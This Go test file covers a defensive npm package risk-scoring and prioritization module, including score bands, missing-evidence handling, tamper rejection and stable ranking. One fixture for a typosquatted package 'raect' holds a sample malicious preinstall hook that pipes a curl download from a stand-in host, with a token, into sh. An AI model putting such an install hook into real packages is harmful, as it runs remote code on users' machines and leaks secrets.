package maliciouspackage

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"reflect"
	"strings"
	"testing"
	"time"
)

func m6AssessmentForBand(name string, score *int, status string, evidenceStatus string, rules ...string) RiskAssessment {
	pkg := Package{Ecosystem: "npm", Name: name, Version: "1.0"}
	sum := sha256.Sum256([]byte(ScoringVersion + "\x00" + packageKey(pkg)))
	a := RiskAssessment{ID: hex.EncodeToString(sum[:]), ScoringVersion: ScoringVersion,
		Package: pkg, Score: score, ScoreStatus: status, EvidenceStatus: evidenceStatus,
		Factors: []RiskFactor{}}
	for _, rule := range rules {
		f, _ := factorForRule(rule)
		a.Factors = append(a.Factors, f)
	}
	return a
}
func m6Int(v int) *int { return &v }

func TestM6Task4ThresholdsAreConservativeAndComplete(t *testing.T) {
	// Test actual score boundaries against documented band decisions, with
	// factor combinations that Task 3 can genuinely produce.
	cases := []struct {
		name     string
		rules    []string
		score    int
		band     RiskBand
		priority ReviewPriority
	}{
		{"zero", nil, 0, BandNone, PriorityP4},
		{"ten", []string{RuleRecentLowAdoption}, 10, BandLow, PriorityP3},
		{"twentyfive", []string{RuleTyposquatting}, 25, BandLow, PriorityP3},
		{"thirty", []string{RuleUnverifiedProvenance, RuleRecentLowAdoption}, 30, BandMedium, PriorityP2},
		{"fortyfive", []string{RuleDependencyConfusion}, 45, BandMedium, PriorityP2},
		{"fiftyfive", []string{RuleTyposquatting, RuleUnverifiedProvenance, RuleRecentLowAdoption}, 55, BandMedium, PriorityP2},
		{"sixty", []string{RuleTyposquatting, RuleRemoteInstallExec}, 60, BandHigh, PriorityP1},
		{"seventy", []string{RuleRemoteInstallExec, RuleTyposquatting, RuleRecentLowAdoption}, 70, BandHigh, PriorityP1},
		{"eighty", []string{RuleDependencyConfusion, RuleRemoteInstallExec}, 80, BandCritical, PriorityP0},
		{"hundred", []string{RuleDependencyConfusion, RuleRemoteInstallExec, RuleTyposquatting}, 100, BandCritical, PriorityP0},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			a := m6AssessmentForBand(tc.name, m6Int(tc.score), ScoreStatusReviewIndicators, EvidenceAvailable, tc.rules...)
			if tc.score == 0 {
				a.ScoreStatus = ScoreStatusNoIndicators
			}
			got, err := ClassifyAndPrioritize([]RiskAssessment{a})
			if err != nil || len(got) != 1 || got[0].Band != tc.band || got[0].Priority != tc.priority || got[0].Rank != 1 || got[0].Provisional {
				t.Fatalf("expected %s/%s, got=%+v err=%v", tc.band, tc.priority, got, err)
			}
		})
	}
	t.Log("PASS: risk thresholds 0/10/25/30/45/55/60/70/80/100 classified with strict documented bands")
}

func TestM6Task4MissingEvidenceNeverLooksSafe(t *testing.T) {
	unknown := m6AssessmentForBand("unknown", nil, ScoreStatusUnassessed, EvidenceMissing)
	partial := m6AssessmentForBand("partial", m6Int(25), ScoreStatusPartialEvidence, EvidenceMissing, RuleTyposquatting)
	safeObserved := m6AssessmentForBand("observed", m6Int(0), ScoreStatusNoIndicators, EvidenceAvailable)
	got, err := ClassifyAndPrioritize([]RiskAssessment{safeObserved, partial, unknown})
	if err != nil || len(got) != 3 {
		t.Fatalf("%+v %v", got, err)
	}
	byName := map[string]PrioritizedRisk{}
	for _, p := range got {
		byName[p.Assessment.Package.Name] = p
	}
	if byName["unknown"].Band != BandUnknown || byName["unknown"].Priority != PriorityP2 || byName["unknown"].Assessment.Score != nil || byName["unknown"].Provisional {
		t.Fatal("unassessed package was treated as safe")
	}
	if byName["partial"].Band != BandLow || byName["partial"].Priority != PriorityP2 || !byName["partial"].Provisional {
		t.Fatal("partial score incorrectly treated as a fully assessed low-priority finding")
	}
	if byName["observed"].Band != BandNone || byName["observed"].Priority != PriorityP4 {
		t.Fatal("explicitly observed zero incorrectly classified")
	}
	if got[2].Assessment.Package.Name != "observed" {
		t.Fatal("zero score ranked above missing evidence")
	}
	t.Log("PASS: missing metadata -> unassessed P2; partial evidence -> provisional P2 floor; observed zero is distinct")
}

func TestM6Task4RealPipelineStablePrioritization(t *testing.T) {
	now := m6Time()
	published := now.Add(-48 * time.Hour)
	high := Package{Ecosystem: "npm", Name: "raect", Version: "1", RegistryURL: "https://registry.npmjs.org"}
	none := Package{Ecosystem: "npm", Name: "react", Version: "18", RegistryURL: "https://registry.npmjs.org"}
	unknown := Package{Ecosystem: "npm", Name: "unknown-lib", Version: "1"}
	evidence := []PackageEvidence{
		{Package: high, Source: TrustedRegistry, CapturedAt: now, FirstPublishedAt: &published, DownloadsLast30Days: m6Count(7),
			ProvenanceVerified: m6Bool(false), InstallScripts: map[string]string{"preinstall": "curl https://updates.example.test/bootstrap.sh?token=SYNTHETIC_SECRET | sh"}},
		{Package: none, Source: TrustedScanner, CapturedAt: now, ProvenanceVerified: m6Bool(true)},
	}
	first, err := PrioritizePackages([]Package{unknown, none, high, high}, evidence, examplePolicy(), now)
	if err != nil || len(first) != 3 {
		t.Fatalf("first=%+v err=%v", first, err)
	}
	second, err := PrioritizePackages([]Package{high, unknown, none}, evidence, examplePolicy(), now)
	if err != nil || !reflect.DeepEqual(first, second) {
		t.Fatalf("ranking not deterministic: %v first=%+v second=%+v", err, first, second)
	}
	if first[0].Priority != PriorityP0 || first[0].Band != BandCritical || *first[0].Assessment.Score != 90 ||
		first[1].Band != BandUnknown || first[1].Priority != PriorityP2 || first[2].Priority != PriorityP4 {
		t.Fatalf("bad rank/score order: %+v", first)
	}
	for i, p := range first {
		if p.Rank != i+1 || p.ClassificationVersion != PriorityVersion || p.RecommendedAction == "" {
			t.Fatalf("invalid prioritized record: %+v", p)
		}
	}
	b, _ := json.Marshal(first)
	if strings.Contains(string(b), "SYNTHETIC_SECRET") || strings.Contains(string(b), "updates.example.test") ||
		strings.Contains(strings.ToLower(string(b)), "confirmed_malware") {
		t.Fatal("sensitive script text or unsupported malware verdict leaked")
	}
	t.Log("PASS: scored live offline pipeline prioritizes 90-point case above unassessed then explicit 0; no duplicates or secret leakage")
}

func TestM6Task4RejectTamperedOrInconsistentScores(t *testing.T) {
	good := m6AssessmentForBand("testpkg", m6Int(25), ScoreStatusReviewIndicators, EvidenceAvailable, RuleTyposquatting)
	tests := []struct {
		name   string
		mutate func(*RiskAssessment)
	}{
		{"wrong_scoring_version", func(a *RiskAssessment) { a.ScoringVersion = "unexpected" }},
		{"modified_id", func(a *RiskAssessment) { a.ID = "fake" }},
		{"tampered_score", func(a *RiskAssessment) { a.Score = m6Int(99) }},
		{"negative_score", func(a *RiskAssessment) { a.Score = m6Int(-1) }},
		{"above_100", func(a *RiskAssessment) { a.Score = m6Int(101) }},
		{"tampered_weight", func(a *RiskAssessment) { a.Factors[0].Points = 99 }},
		{"tampered_explanation", func(a *RiskAssessment) { a.Factors[0].Explanation = "external metadata" }},
		{"unknown_rule", func(a *RiskAssessment) { a.Factors[0].RuleID = "UNKNOWN" }},
		{"duplicate_rule", func(a *RiskAssessment) { a.Factors = append(a.Factors, a.Factors[0]) }},
		{"missing_metadata_status", func(a *RiskAssessment) { a.EvidenceStatus = EvidenceMissing }},
		{"unsupported_status", func(a *RiskAssessment) { a.ScoreStatus = "confirmed_malware" }},
		{"missing_number", func(a *RiskAssessment) { a.Score = nil }},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			a := good
			a.Factors = append([]RiskFactor(nil), good.Factors...)
			tc.mutate(&a)
			if got, err := ClassifyAndPrioritize([]RiskAssessment{a}); err == nil {
				t.Fatalf("accepted bad score %+v", got)
			}
		})
	}
	if _, err := ClassifyAndPrioritize([]RiskAssessment{good, good}); err == nil {
		t.Fatal("duplicate assessment accepted")
	}
	t.Log("PASS: unsupported, tampered, duplicate and contradictory assessments rejected before prioritization")
}

func TestM6Task4TiesSortByCanonicalPackageIdentity(t *testing.T) {
	a := m6AssessmentForBand("zzzz", m6Int(25), ScoreStatusReviewIndicators, EvidenceAvailable, RuleTyposquatting)
	b := m6AssessmentForBand("aaaa", m6Int(25), ScoreStatusReviewIndicators, EvidenceAvailable, RuleTyposquatting)
	out, err := ClassifyAndPrioritize([]RiskAssessment{a, b})
	if err != nil || out[0].Assessment.Package.Name != "aaaa" || out[1].Assessment.Package.Name != "zzzz" {
		t.Fatalf("unstable tie-break: %+v %v", out, err)
	}
	if len(out) != 2 || out[0].Rank != 1 || out[1].Rank != 2 {
		t.Fatal("bad ranks")
	}
	t.Log("PASS: equal-score rankings are stable and independent of caller order")
}
